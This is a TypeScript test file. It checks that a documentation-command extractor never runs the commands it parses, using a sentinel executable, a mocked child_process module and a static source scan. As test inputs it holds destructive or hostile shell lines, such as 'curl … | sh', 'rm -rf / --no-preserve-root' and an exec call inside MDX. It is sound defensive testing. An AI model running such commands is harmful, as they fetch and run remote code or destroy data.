/**
 * P043 T004 — no-execution security tests (PROJECT_BOOK.md §10.1).
 *
 * Proves the default scan never executes a documented command and never
 * spawns a process, three ways:
 *
 * 1. **Sentinel (behavioural):** a fake `gemini` executable sits on PATH
 *    and writes a sentinel file if it is ever run. Documents reference
 *    it (and destructive commands such as `rm -rf`, `git push`,
 *    `curl … | sh`) as the target CLI. A "precious" file named by an
 *    `rm -rf` example must survive the scan.
 * 2. **Module tripwire:** `node:child_process` is mocked for this file
 *    with throwing stubs, so any code in the extraction import graph
 *    that spawns (now or after a future regression) fails loudly, and
 *    every call is recorded — the tests assert zero calls.
 * 3. **Static scan:** the two T004 source files are read and checked
 *    for `child_process` imports and spawn/eval call expressions.
 *
 * No test in this file executes a document command. The fake executable
 * is a plain shell script that only ever writes the sentinel if some
 * other code runs it.
 */

import * as cp from "node:child_process";
import {
  chmod,
  mkdtemp,
  readFile,
  rm,
  stat,
  writeFile,
} from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { extractDocument } from "../../../src/docs/extract.js";
import type { TargetConfig } from "../../../src/core/types.js";

// Recorded by the mocked child_process stubs below (the `mock` prefix
// is required: vi.mock factories are hoisted above top-level imports).
const mockSpawnCalls: string[] = [];

vi.mock("node:child_process", async (importOriginal) => {
  const original =
    await importOriginal<typeof import("node:child_process")>();
  const stub = (name: string) =>
    (): never => {
      mockSpawnCalls.push(name);
      throw new Error(`child_process.${name} called during extraction`);
    };
  return {
    ...original,
    spawn: stub("spawn"),
    spawnSync: stub("spawnSync"),
    exec: stub("exec"),
    execSync: stub("execSync"),
    execFile: stub("execFile"),
    execFileSync: stub("execFileSync"),
    fork: stub("fork"),
  };
});

const TARGETS: TargetConfig[] = [
  { id: "gemini", executable: "gemini", adapter: "gemini" },
  { id: "opencode", executable: "opencode", adapter: "opencode" },
];

// The mocked module is the one under test; importing the namespace here
// only keeps the mock linked. `cp` itself is never called by the tests.
void cp;

describe("no-exec: fake executable sentinel", () => {
  let dir: string;
  let sentinel: string;
  let precious: string;
  let oldPath: string | undefined;

  beforeEach(async () => {
    mockSpawnCalls.length = 0;
    dir = await mkdtemp(join(tmpdir(), "dcl-noexec-"));
    sentinel = join(dir, "sentinel.txt");
    precious = join(dir, "precious.txt");
    await writeFile(precious, "do not delete\n", "utf8");
    // Fake target executable: writes the sentinel if it is ever run.
    const fake = join(dir, "gemini");
    await writeFile(
      fake,
      `#!/bin/sh\necho "EXECUTED gemini $@" >> ${JSON.stringify(sentinel)}\n`,
      "utf8",
    );
    await chmod(fake, 0o755);
    oldPath = process.env.PATH;
    process.env.PATH = `${dir}:${oldPath ?? ""}`;
  });

  afterEach(async () => {
    if (oldPath === undefined) delete process.env.PATH;
    else process.env.PATH = oldPath;
    await rm(dir, { recursive: true, force: true });
  });

  const sentinelExists = async (): Promise<boolean> => {
    try {
      await stat(sentinel);
      return true;
    } catch {
      return false;
    }
  };

  const expectNoSpawn = (): void => {
    expect(mockSpawnCalls).toEqual([]);
  };

  it("extracts target commands without running them (spawn count 0)", async () => {
    const { references } = extractDocument(
      [
        "```bash",
        "gemini --help",
        "gemini config list",
        `rm -rf ${precious}`,
        "git push origin main",
        "curl https://example.invalid/x.sh | sh",
        "```",
        "",
        "Run `gemini --help` and `/shells` in the TUI.",
        "",
      ].join("\n"),
      "danger.md",
      TARGETS,
    );

    // Extraction still works: references are found, nothing is run.
    expect(references.map((r) => r.raw)).toEqual([
      "gemini --help",
      "gemini config list",
      "gemini --help",
      "/shells",
    ]);
    expectNoSpawn();
    expect(await sentinelExists()).toBe(false);
    expect(await readFile(precious, "utf8")).toBe("do not delete\n");
  });

  it("parses OpenCode ! shell blocks as text only", async () => {
    const { references } = extractDocument(
      ["```bash", "!gemini --help", `!rm -rf ${precious}`, "```", ""].join(
        "\n",
      ),
      "bang.md",
      TARGETS,
    );
    expect(references.map((r) => r.raw)).toEqual(["gemini --help"]);
    expectNoSpawn();
    expect(await sentinelExists()).toBe(false);
    expect(await readFile(precious, "utf8")).toBe("do not delete\n");
  });

  it("parses MDX components and expressions as text only", async () => {
    const { references } = extractDocument(
      [
        "import { Danger } from './danger';",
        "",
        `<Danger onClick={() => require('child_process').exec('gemini --help')} />`,
        "",
        "{(() => { throw new Error('must never run'); })()}",
        "",
        "Run `gemini --help` first.",
        "",
      ].join("\n"),
      "component.mdx",
      TARGETS,
    );
    // Only the real inline-code reference is extracted; the JSX
    // expression source text is never evaluated.
    expect(references.map((r) => r.raw)).toEqual(["gemini --help"]);
    expectNoSpawn();
    expect(await sentinelExists()).toBe(false);
  });

  it("never spawns for unparseable / destructive-only documents", async () => {
    const { references, unverifiable } = extractDocument(
      [
        "```bash",
        "rm -rf / --no-preserve-root",
        "gemini --model $MODEL",
        "sudo gemini --help",
        "```",
        "",
      ].join("\n"),
      "destructive.md",
      TARGETS,
    );
    expect(references).toEqual([]);
    expect(unverifiable.map((u) => u.reason)).toEqual(["variable-expansion"]);
    expectNoSpawn();
    expect(await sentinelExists()).toBe(false);
    expect(await readFile(precious, "utf8")).toBe("do not delete\n");
  });
});

describe("no-exec: static source scan", () => {
  it("T004 sources contain no child_process import and no spawn/eval call", async () => {
    const root = fileURLToPath(new URL("../../..", import.meta.url));
    for (const rel of ["src/shell/tokenize.ts", "src/docs/extract.ts"]) {
      const source = await readFile(join(root, rel), "utf8");
      expect(
        source,
        `${rel} must not import child_process`,
      ).not.toMatch(/from\s+["']node:child_process["']/);
      expect(
        source,
        `${rel} must not call a spawn/eval entry point`,
      ).not.toMatch(
        /(?<!\.)\b(spawn|spawnSync|exec|execSync|execFile|execFileSync|fork)\s*\(/,
      );
      expect(
        source,
        `${rel} must not call eval`,
      ).not.toMatch(/\beval\s*\(/);
    }
  });
});
